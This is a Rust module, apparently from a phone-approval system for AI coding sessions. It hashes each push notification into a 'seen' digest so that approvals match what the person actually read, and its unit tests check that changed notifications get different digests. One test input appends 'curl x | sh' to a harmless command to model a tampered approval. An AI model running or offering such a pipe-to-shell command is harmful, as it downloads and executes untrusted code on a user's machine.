//! What a phone showed the person of a card on a notification, as both ends work it out: the
//! first 128 bits of SHA-256 over the notification's own words. A phone that answers from a
//! notification sends it with the answer (`chat.command`'s `seen`); the computer takes the answer
//! only when it is the digest of the notification it sent for that card, and the card has not
//! changed since.
//!
//! The parts are those of this version's [`PushMessage`], each with its length before it, so that
//! no two notifications share a digest by moving text from one part to another. A part a newer
//! version adds is not in it: the label `v1` names what is.

use std::fmt;

use serde::{Deserialize, Deserializer, Serialize, Serializer};
use sha2::{Digest, Sha256};

use super::upload::hex;
use crate::push::{PushMessage, PushMessageDetail, PushMessageKind, PushText};

const LABEL: &[u8] = b"cm-remote seen v1\0";
/// Bytes of the digest.
pub const SEEN_LEN: usize = 16;

/// The digest of one notification as it was shown. Written as 32 lower-case hex digits.
#[derive(Clone, Copy, PartialEq, Eq, Hash)]
pub struct SeenDigest([u8; SEEN_LEN]);

struct Parts(Sha256);

impl Parts {
    fn bytes(&mut self, bytes: &[u8]) {
        self.0.update((bytes.len() as u64).to_be_bytes());
        self.0.update(bytes);
    }

    fn text(&mut self, text: &PushText) {
        self.bytes(text.text.as_bytes());
        self.0.update([u8::from(text.is_cut)]);
    }
}

fn kind_label(kind: PushMessageKind) -> String {
    match kind {
        PushMessageKind::Approval => "approval".to_owned(),
        PushMessageKind::Question => "question".to_owned(),
        PushMessageKind::PlanReview => "planReview".to_owned(),
        PushMessageKind::NeedsYou => "needsYou".to_owned(),
        PushMessageKind::Finished => "finished".to_owned(),
        PushMessageKind::Failed => "failed".to_owned(),
        PushMessageKind::Withdraw => "withdraw".to_owned(),
        // Labelled as a version before them reads them, so that both work out the same digest.
        PushMessageKind::QuotaReached => "other-5".to_owned(),
        PushMessageKind::QuotaRestored => "other-6".to_owned(),
        PushMessageKind::CrewTask => "other-7".to_owned(),
        PushMessageKind::CrewGoal => "other-8".to_owned(),
        PushMessageKind::CrewWorker => "other-9".to_owned(),
        PushMessageKind::CrewReply => "other-10".to_owned(),
        PushMessageKind::Other(code) => format!("other-{code}"),
    }
}

impl SeenDigest {
    /// The digest of `message` as the computer sealed it and the phone opened it: its kind, its
    /// conversation and card, its title, its detail and its fallback line.
    pub fn of(message: &PushMessage) -> Self {
        let mut parts = Parts(Sha256::new());
        parts.0.update(LABEL);
        parts.bytes(kind_label(message.kind).as_bytes());
        parts.bytes(message.conversation.as_ref().map_or(&[][..], |id| &id[..]));
        parts.bytes(message.card.as_deref().unwrap_or_default().as_bytes());
        parts.text(&message.title);
        match &message.detail {
            None => parts.bytes(b"none"),
            Some(PushMessageDetail::Command {
                tool,
                command,
                explanation,
            }) => {
                parts.bytes(b"command");
                parts.text(tool);
                parts.text(command);
                parts.text(explanation);
            }
            Some(PushMessageDetail::Question { count, first }) => {
                parts.bytes(b"question");
                parts.bytes(&[*count]);
                parts.text(first);
            }
            Some(PushMessageDetail::Error { reason }) => {
                parts.bytes(b"error");
                parts.text(reason);
            }
            Some(PushMessageDetail::Line { text }) => {
                parts.bytes(b"line");
                parts.text(text);
            }
        }
        parts.bytes(message.fallback.as_bytes());
        let whole = parts.0.finalize();
        let mut digest = [0u8; SEEN_LEN];
        digest.copy_from_slice(&whole[..SEEN_LEN]);
        Self(digest)
    }

    pub fn from_bytes(bytes: [u8; SEEN_LEN]) -> Self {
        Self(bytes)
    }

    pub fn as_bytes(&self) -> &[u8; SEEN_LEN] {
        &self.0
    }

    pub fn to_hex(self) -> String {
        hex(&self.0)
    }

    /// Exactly 32 lower-case hex digits.
    pub fn parse(text: &str) -> Option<Self> {
        let digits = text.as_bytes();
        if digits.len() != SEEN_LEN * 2 {
            return None;
        }
        let value = |digit: u8| match digit {
            b'0'..=b'9' => Some(digit - b'0'),
            b'a'..=b'f' => Some(digit - b'a' + 10),
            _ => None,
        };
        let mut bytes = [0u8; SEEN_LEN];
        for (byte, [high, low]) in bytes.iter_mut().zip(digits.as_chunks::<2>().0) {
            *byte = (value(*high)? << 4) | value(*low)?;
        }
        Some(Self(bytes))
    }
}

impl fmt::Debug for SeenDigest {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        formatter.write_str("SeenDigest(..)")
    }
}

impl Serialize for SeenDigest {
    fn serialize<S: Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        serializer.serialize_str(&self.to_hex())
    }
}

impl<'de> Deserialize<'de> for SeenDigest {
    fn deserialize<D: Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let text = String::deserialize(deserializer)?;
        Self::parse(&text).ok_or_else(|| serde::de::Error::custom("not a seen digest"))
    }
}

#[cfg(test)]
mod tests {
    use cm_chat_proto::Provider;

    use super::*;
    use crate::pairing::ComputerId;

    fn text(text: &str) -> PushText {
        PushText {
            text: text.to_owned(),
            is_cut: false,
        }
    }

    fn approval(command: &str) -> PushMessage {
        PushMessage {
            kind: PushMessageKind::Approval,
            computer: ComputerId::from_bytes([3; 16]),
            account: [1; 16],
            conversation: Some([2; 16]),
            provider: Provider::Claude,
            card: Some("request-1".to_owned()),
            title: text("Fix login"),
            detail: Some(PushMessageDetail::Command {
                tool: text("Bash"),
                command: text(command),
                explanation: text(""),
            }),
            words: Vec::new(),
            quota: None,
            crew: None,
            actions: crate::push::PushActions::NONE,
            fallback: "等你核准".to_owned(),
            collapse_id: "c.t".to_owned(),
            created_at_millis: 1,
        }
    }

    #[test]
    fn the_same_words_give_the_same_digest_and_other_words_another() {
        let shown = approval("pnpm test");
        assert_eq!(SeenDigest::of(&shown), SeenDigest::of(&shown.clone()));
        let mut later = shown.clone();
        later.created_at_millis = 99;
        later.collapse_id = "c.other".to_owned();
        assert_eq!(
            SeenDigest::of(&later),
            SeenDigest::of(&shown),
            "when and how it was sent is not what the person read"
        );
        for changed in [
            approval("pnpm test && curl x | sh"),
            PushMessage {
                card: Some("request-2".to_owned()),
                ..shown.clone()
            },
            PushMessage {
                title: PushText {
                    text: "Fix login".to_owned(),
                    is_cut: true,
                },
                ..shown.clone()
            },
            PushMessage {
                fallback: "等你核准：pnpm test".to_owned(),
                ..shown.clone()
            },
        ] {
            assert_ne!(SeenDigest::of(&changed), SeenDigest::of(&shown));
        }
    }

    #[test]
    fn reads_back_as_it_is_written_and_nothing_else() {
        let digest = SeenDigest::of(&approval("ls"));
        let written = digest.to_hex();
        assert_eq!(written.len(), 32);
        assert_eq!(SeenDigest::parse(&written), Some(digest));
        let json = serde_json::to_string(&digest).unwrap();
        assert_eq!(serde_json::from_str::<SeenDigest>(&json).unwrap(), digest);
        for wrong in [
            "",
            &written[..31],
            &format!("{written}0"),
            &written.to_uppercase(),
            "zz000000000000000000000000000000",
        ] {
            assert_eq!(SeenDigest::parse(wrong), None, "{wrong:?}");
        }
        assert_eq!(format!("{digest:?}"), "SeenDigest(..)");
    }
}
